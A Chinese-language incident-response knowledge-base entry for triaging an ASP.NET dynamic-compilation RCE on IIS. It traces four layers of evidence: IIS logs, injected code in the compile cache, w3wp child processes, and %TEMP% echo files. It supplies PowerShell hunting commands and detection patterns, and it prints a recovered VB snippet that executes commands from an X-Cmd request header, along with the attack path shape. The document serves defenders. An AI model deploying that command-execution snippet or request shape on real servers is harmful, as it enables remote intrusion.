---
id: defense-incident-response-iis-aspnet-dynamic-compile-rce-four-layer-triage
title: IIS/ASP.NET 动态编译注入 RCE（CVE-2026-142748）应急定性四层证据链：IIS 日志 WinSxS/aspnet_webadmin 路径 200 → Temporary ASP.NET Files 注入残留 → w3wp 派生 vbc/cmd/whoami 进程 → %TEMP% 回显文件互证
type: scenario
domain: defense
path: defense/incident-response
technique: iis-aspnet-dynamic-compile-rce-four-layer-evidence-triage
tags:
- defense
- incident-response
- iis
- aspnet
- dotnet
- rce
- triage
- iis-log
- windows
- process-chain
cve:
- CVE-2026-142748
severity: critical
confidence: high
status: draft
affected_versions: .NET Framework 3.5 及 4.6.2 ~ 4.8.1（IIS + 经典 ASP.NET 运行时动态编译）
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/defense/incident-response/defense-incident-response-iis-aspnet-dynamic-compile-rce-four-layer-triage/
draft: false
kb_aliases:
- ASP.NET 动态编译注入 RCE 应急
- CVE-2026-142748 应急响应
- NemesIIS 应急排查
- IIS 动态编译 RCE 取证
- Temporary ASP.NET Files 注入残留
- w3wp 派生 vbc.exe 排查
- WinSxS aspnet_webadmin 路径 200
- X-Cmd 请求头 whoami 回显
- IIS 日志 UTC 时间换算
---

## 一句话结论

IIS 站点的命令执行类告警（如 whoami）只是结果不是入口：按「请求（IIS 日志里 `WinSxS\...\aspnet_webadmin...\default.aspx` 路径返回 200）→ 编译（`Temporary ASP.NET Files` 出现 `Shared Sub New`/`#ExternalSource` 注入片段）→ 进程（`w3wp.exe` 派生 `vbc.exe`、`cmd.exe`、`whoami.exe`）→ 落地（`%TEMP%` 回显文件，如 `poc_nemesiis_rce.txt`）」四层互证，即可定性 ASP.NET 动态编译注入 RCE 已执行；告警只是抽样，必须按路径特征全量翻 IIS 日志才能找齐来源（本例 23 个来源 IP、5 个确认执行）。

## 原理

- **漏洞机制**：.NET Framework 的 ASP.NET 动态编译管线对代码生成控制不当——IIS 处理含特殊字符（如编码引号或行分隔符）的请求 URL 路径时，这些字符可逃逸出动态生成源码中的编译器指令，未经认证的单个特制 HTTP 请求即可在 Web 应用程序权限（IIS 应用池身份）下执行任意代码。受影响的是 .NET Framework 3.5 及 4.6.2 ~ 4.8.1 上同时启用 IIS 与经典 ASP.NET（允许运行时动态编译）的主机；.NET Core、.NET 5+ 与 ASP.NET Core 不受影响。
- **为什么日志里是「WinSxS 路径 + 200」**：攻击请求的路径形如 `.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_<标识>/default.aspx/?...`（带多段 `..`/长点串等特殊构造），它不是业务页面，但被 ASP.NET 接手进入动态编译并执行，所以访问日志是 200 而不是 404 兜底。注意 200 只说明请求被处理，不说明代码执行成功，最终判据要落到主机侧。
- **为什么编译缓存里有注入代码**：动态编译产物与生成的源码落在 `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files`。注入页的 `Shared Sub New`（模块构造器）在页面类加载时先执行；现场看到的注入代码通过 `HttpContext.Current.Request.Headers("X-Cmd")` 取命令、`CreateObject("WScript.Shell").Exec(...)` 执行并把 StdOut 写回响应；另一变体用 `System.Diagnostics.Process.Start` 跑 `whoami.exe`，把回显写到 `%TEMP%\poc_nemesiis_rce.txt`，并用响应头 `X-Marker`/`X-Proc`/`X-File` 回传。
- **为什么会出现 `vbc.exe`**：注入的是 VB 代码，ASP.NET 动态编译会拉起 VB 编译器 `vbc.exe`，其父进程是 `w3wp.exe`；随后 `cmd.exe`、`whoami.exe` 由 `w3wp.exe`（或编译产物执行链）派生，进程父子关系与「编译→执行」顺序对得上。
- **时间对账**：IIS 日志默认按 UTC 记录，比本地时间（UTC+8）少 8 小时——本地 03:46 对应日志里前一天 19:46，排时间线要统一时区。
- **落地文件的含义**：`%TEMP%` 里的 `poc_nemesiis_rce.txt`、`o`、`e` 是命令回显的副产品，内容与 whoami 输出对应；它不是自启动后门，而是执行成功的物证。

## 触发条件

- 目标为 Windows Server + IIS + 经典 ASP.NET（.NET Framework 3.5 或 4.6.2 ~ 4.8.1，允许运行时动态编译），HTTP/HTTPS 端口对攻击者可达。
- 出现命令执行类告警（如规则名含 whoami），或 IIS 日志出现异常路径 200 命中，需要确认「是探测还是已执行」。
- 排查者能读取 IIS W3SVC 日志、`Temporary ASP.NET Files` 编译缓存、进程列表/进程创建事件与 `%TEMP%`；需先固证再处置（先备份日志、导出事件日志、记录进程快照，再封禁/隔离）。

## 利用步骤

1. **先固证再动手**：备份 IIS 日志（`copy C:\inetpub\logs\LogFiles\W3SVC1\*.log C:\IR_tmp\ /y`）；`wevtutil epl` 导出 Security/System/Application；`Get-CimInstance Win32_Process | Select ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine` 记录进程快照；虚拟机优先打快照。业务不能停时先封源 IP、加 WAF 规则再隔离。
2. **读 IIS 日志**（先做 UTC 换算）：按路径特征过滤，不要只按告警里那一个来源 IP 过滤：
   - `findstr /i /c:"WinSxS" /c:"aspnet_webadmin" *.log`
   - `findstr /i /c:"X-Cmd" /c:"X-Marker" /c:"HttpContext" /c:"#If" *.log`
   命中行形如 `/.../WinSxS/amd64_netfx4-aspnet_webadmin_.../default.aspx/?...` 且 `sc-status=200`。
3. **查编译缓存**：在 `Temporary ASP.NET Files` 递归搜 `*.cs`/`*.aspx` 里的 `WScript|X-Cmd|Shared Sub New`（并留意 `#ExternalSource`），定位注入片段。
4. **查进程链**：找 `w3wp.exe` 派生的 `vbc.exe`、`cmd.exe`、`whoami.exe`、`powershell.exe`，核对父子关系与命令行。
5. **查落地文件**：在 `%TEMP%`/`C:\Windows\Temp` 按文件名查找回显文件（如 `poc_nemesiis_rce.txt`、`o`、`e`），内容应能与命令输出对应。
6. **按行为归类来源 IP**：
   - 探测类：只请求了路径，没有 200 命中，或落在 404；
   - 执行类：命中 WinSxS 路径且 200，后续有 `%TEMP%` 落地文件或派生进程；
   - 执行类再分三档：探权（whoami、hostname）、侦察（PowerShell 列目录、读配置）、试探（调用 machineKey 相关接口）。
7. **判定标准**：200 命中 + 编译残留 + 派生进程或落地文件（至少两项）→ 已执行；只有 404/400 且无编译残留 → 仅探测；日志缺失、缓存已回收 → 待观察，转持续监控。

## PoC

```powershell
# 编译缓存里的注入残留（预期命中 WScript / X-Cmd / Shared Sub New）
$tmp='C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files'
Get-ChildItem $tmp -Recurse -File -Include *.cs,*.aspx -ErrorAction SilentlyContinue |
  Select-String -Pattern 'WScript|X-Cmd|Shared Sub New' -List |
  Select-Object Path,LineNumber

# w3wp 派生的可疑子进程
Get-CimInstance Win32_Process |
  Where-Object { $_.Name -in 'cmd.exe','powershell.exe','whoami.exe','vbc.exe' } |
  ForEach-Object {
    $pp=(Get-CimInstance Win32_Process -Filter "ProcessId=$($_.ParentProcessId)").Name
    [pscustomobject]@{PID=$_.ProcessId;Name=$_.Name;Parent=$pp;Cmd=$_.CommandLine}
  } | Format-Table -Auto

# 落地回显文件
Get-ChildItem C:\Windows\Temp -Recurse -File -ErrorAction SilentlyContinue |
  Where-Object { $_.Name -in 'poc_nemesiis_rce.txt','o','e' } |
  Select-Object LastWriteTime,Length,FullName
```

```text
# IIS 日志命中行形态（示例化）
GET /.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_<标识>/default.aspx/?... 200
```

```vb
' 编译缓存中注入页的典型片段（原文截图脱敏）
Shared Sub New
  Dim r = HttpContext.Current.Response
  Dim o = CreateObject("WScript.Shell").Exec(HttpContext.Current.Request.Headers("X-Cmd"))
  r.Write(o.StdOut.ReadAll()) : r.End
End Sub
' 另一变体：Process.Start("whoami.exe")，设 X-Marker / X-Proc / X-File 响应头，
' 并把回显写到 %TEMP%\poc_nemesiis_rce.txt
```

## 变体与关联

- **注入页回显变体**：① `CreateObject("WScript.Shell").Exec(Request.Headers("X-Cmd"))` 直接命令回显；② `System.Diagnostics.Process.Start` 执行 `whoami.exe`，响应头 `X-Marker: hackedhacked`、`X-Proc: <进程名>:<PID>`、`X-File: <回显文件路径>`，输出写 `%TEMP%\poc_nemesiis_rce.txt`；③ 仅 `r.AddHeader("X<hash>", CStr(280985-2717) & ":" & CStr(280985-2717-2717))` 这类计算值响应头，用于自动化扫描器确认执行、不依赖命令回显。日志里还可见带漏洞别名的专用 PoC 客户端 UA。
- **关联**：[[defense-incident-response-iis-apppool-rce-impact-delayed-credential-risk]]（确认执行后的影响面与凭据/密钥处置）、[[defense-hardening-aspnet-dynamic-compile-rce-patch-switch-filter-machinekey-audit]]（修复缓解与审计开启）、[[web-dotnet-aspnet-webshell-compiled-assembly-evasion]]（Temporary ASP.NET Files 编译产物的查杀与免杀）、[[defense-incident-response-windows-cli-only-triage-command-matrix]]（无图形界面时的 Windows 应急命令矩阵）、[[defense-incident-response-windows-persistence-triage-run-schtask-service]]（同机持久化面排查）。
- **边界**：单看日志会误判、单看进程会漏历史，四层要能互相对上；编译缓存会被回收、进程是瞬时状态，事发几小时后再查可能只剩日志，所以要先固证；没有内存镜像时无法排除内存马。

## 检测与防御

- **检测**：告警规则不要只看命令关键字（whoami 是结果不是入口），同时监控异常路径形态与 200 命中（含 `WinSxS`、`aspnet_webadmin`、多段 `..`/编码引号/行分隔符等特殊字符的 URL）；监控 `w3wp.exe` 派生 `vbc.exe`/`cmd.exe`/`powershell.exe`/`whoami.exe`。
- **审计**：开启 4688 进程创建命令行审计（`auditpol /set /subcategory:"进程创建" /success:enable /failure:enable`，并置 `ProcessCreationIncludeCmdLine_Enabled=1`，或 Sysmon），否则只能靠 IIS 日志与临时文件倒推父子链；IIS 日志留存天数要足够（原文建议 180 天）。
- **防御**：按 .NET Framework 版本打补丁根治；收敛公网暴露面（IIS 管理面与业务站点不要无前置代理直出公网）；先固证再清除，清除永远在留证之后。
